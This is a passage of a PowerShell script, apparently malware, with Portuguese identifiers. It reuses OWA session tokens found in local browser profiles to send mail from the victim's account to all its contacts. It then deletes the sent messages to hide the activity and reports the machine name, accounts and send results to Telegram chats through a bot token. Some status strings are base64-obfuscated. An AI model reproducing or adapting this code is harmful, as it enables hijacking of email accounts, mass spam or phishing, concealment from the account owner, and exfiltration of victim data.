                        $limite = $true
                        $erroTrava = if ($res.status -eq 403) { ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('Q29udGEgc3VzcGVuc2EgKEhUVFAgNDAzKQ=='))) } else { ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('TGltaXRlIGRpw6FyaW8gYXRpbmdpZG8gKEhUVFAgNDI5KQ=='))) }
                        break
                    }
                }
                Start-Sleep -Milliseconds 300
            }
            $naoEnviados = @($contatos | Where-Object { $enviados -notcontains $_.email } | ForEach-Object { $_.email })
            $envioTodos = [PSCustomObject]@{
                de = $src.conta; total = $contatos.Count; enviados = $ok; falhas = $falhas
                perfil = "$($src.navegador)/$($src.perfil)"
            }
            if ($limite) {
                $envioTodos | Add-Member -MemberType NoteProperty -Name limite_atingido -Value $true
                $envioTodos | Add-Member -MemberType NoteProperty -Name erro_trava -Value $erroTrava
            }
            if ($quebra) { $envioTodos | Add-Member -MemberType NoteProperty -Name quebra -Value $quebra }
            if ($ListaTok -and (($enviados.Count -gt 0) -or ($naoEnviados.Count -gt 0))) {
                $listaText = Build-ListaText $src.conta $enviados $naoEnviados
                $listaRes = @()
                foreach ($chat in ($ListaChatId -split ',')) {
                    $chat = $chat.Trim()
                    if (-not $chat) { continue }
                    if ($listaText.Length -le 4000) {
                        $listaRes += Send-TgMsg $ListaTok $chat $listaText
                    } else {
                        $bloco = @(); $tam = 0
                        foreach ($linha in ($listaText -split "`n")) {
                            if (($tam + $linha.Length + 1) -gt 4000 -and $bloco.Count -gt 0) {
                                $listaRes += Send-TgMsg $ListaTok $chat ($bloco -join "`n")
                                $bloco = @(); $tam = 0
                            }
                            $bloco += $linha; $tam += $linha.Length + 1
                        }
                        if ($bloco.Count -gt 0) { $listaRes += Send-TgMsg $ListaTok $chat ($bloco -join "`n") }
                    }
                }
                $envioTodos | Add-Member -MemberType NoteProperty -Name lista -Value $listaRes
            }
        }
    } else {
        if ($validos.Count -gt 0) {
            $st = "token de leitura válido, mas SEM token de escrita (Mail.Send) — nada enviado"
            $de = $validos[0].conta
        } else {
            $st = "sem_perfil_com_token"
            $de = $null
        }
        $envioTodos = [PSCustomObject]@{ de = $de; total = 0; enviados = 0; falhas = @(); status = $st }
    }
}

$selfDelReport = $null
if ($SelfDelete.IsPresent -or $SelfDeleteAll.IsPresent) {
    $all = $SelfDeleteAll.IsPresent
    $sdSubject = if ($Subject) { $Subject } else { $DEFAULT_SUBJECT }
    $srcDel = $validos | Where-Object { $_.tk_write } | Select-Object -First 1
    if ($srcDel) {
        Start-Sleep -Seconds 2
        $rd = Remove-OWASentMessages $srcDel.tk_write $sdSubject $all
        $selfDelReport = [PSCustomObject]@{
            de = $srcDel.conta
            modo = if ($all) { "tudo" } else { "por_assunto: $sdSubject" }
            apagadas = $rd.apagadas; falhas = $rd.falhas; total_visto = $rd.total_visto
            perfil = "$($srcDel.navegador)/$($srcDel.perfil)"
        }
    } else {
        $selfDelReport = [PSCustomObject]@{ de = $null; apagadas = 0; falhas = @(); total_visto = 0; status = "sem_write" }
    }
}

# ---- esqueleto report v1 (docs/esqueleto-report.md, contrato enviohot.report.v1) ----
function Get-Prop($o, [string]$name) {
    if ($null -eq $o) { return $null }
    $p = $o.PSObject.Properties[$name]
    if ($null -eq $p) { return $null }
    return $p.Value
}
$rDe = [string](Get-Prop $envioTodos 'de')
$rTotal = [int](Get-Prop $envioTodos 'total')
$rEnviados = [int](Get-Prop $envioTodos 'enviados')
# @($null).Count daria 1 (bug medido no smoke 2026-11-24): contar so quando o campo existe
$rawFalhas = Get-Prop $envioTodos 'falhas'
if ($null -eq $rawFalhas) { $rFalhas = 0 } else { $rFalhas = @($rawFalhas).Count }
$rMotivo = [string](Get-Prop $envioTodos 'erro_trava')
if (-not $rMotivo -and $rEnviados -eq 0) { $rMotivo = [string](Get-Prop $envioTodos 'status') }
if (-not $rMotivo -and $rFalhas -gt 0) { $rMotivo = "$rFalhas destinatario(s) com falha" }
if ($null -eq $envioTodos -and $null -ne $envio) {
    $rDe = [string](Get-Prop $envio 'de'); $rTotal = 1
    if ([bool](Get-Prop $envio 'ok')) { $rEnviados = 1 }
    else { $rFalhas = 1; if (-not $rMotivo) { $rMotivo = [string](Get-Prop $envio 'status') } }
}
if ($rDe -eq '') { $rDe = $null }
if ($SelfTest.IsPresent) { $st = 'selftest' }
elseif ($DryRun.IsPresent) { $st = 'dryrun' }
elseif (($validos.Count -eq 0) -and ($vivos.Count -eq 0)) { $st = 'sem_sessao' }
elseif (($null -eq $envioTodos) -and ($null -eq $envio)) { $st = 'sem_envio' }
elseif ($rEnviados -eq 0) { $st = 'erro' }
elseif (($rFalhas -eq 0) -and ($rEnviados -ge $rTotal)) { $st = 'ok' }
else { $st = 'parcial' }
# sem_sessao SEMPRE carrega motivo (o campo nunca fica vazio no esqueleto)
# E-20261130-03: guarda movida para DEPOIS do calculo de $st (antes era guarda
# morta: lia $st antes de qualquer atribuição 'sem_sessao' existir).
if ($st -eq 'sem_sessao' -and (-not $rMotivo)) { $rMotivo = 'sem_sessao' }

$out = [PSCustomObject]@{
    schema   = 'enviohot.report.v1'
    maquina  = $env:COMPUTERNAME
    timestamp = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
    status   = $st
    resumo   = [PSCustomObject]@{ de = $rDe; total = $rTotal; enviados = $rEnviados; falhas = $rFalhas; motivo = $rMotivo }
    navegadores_fechados = $fechados
    recuperacao = $recuperacao
    decisao   = $decisao
    envio     = $envio
    envio_todos = $envioTodos
    self_delete = $selfDelReport
    perfis    = $results
}

$telegram = $null
if ($SelfTest.IsPresent) {
    # Checagem por maquina: sessao detectada + report, SEM disparo de envio e SEM Telegram.
    $out | Add-Member -MemberType NoteProperty -Name self_test -Value $true
    $out | ConvertTo-Json -Depth 6
    if (($validos.Count -gt 0) -or ($vivos.Count -gt 0)) { exit 0 } else { exit 9 }
}
if ($TgTok -and $TelegramChatId -and -not $NoTelegram.IsPresent) {
    $telegram = @()
    foreach ($chat in ($TelegramChatId -split ',')) {
        $chat = $chat.Trim()
        if ($chat) { $telegram += Send-TgMsg $TgTok $chat (Build-ReportText $out) }
    }
}
$out | Add-Member -MemberType NoteProperty -Name telegram -Value $telegram
$out | ConvertTo-Json -Depth 6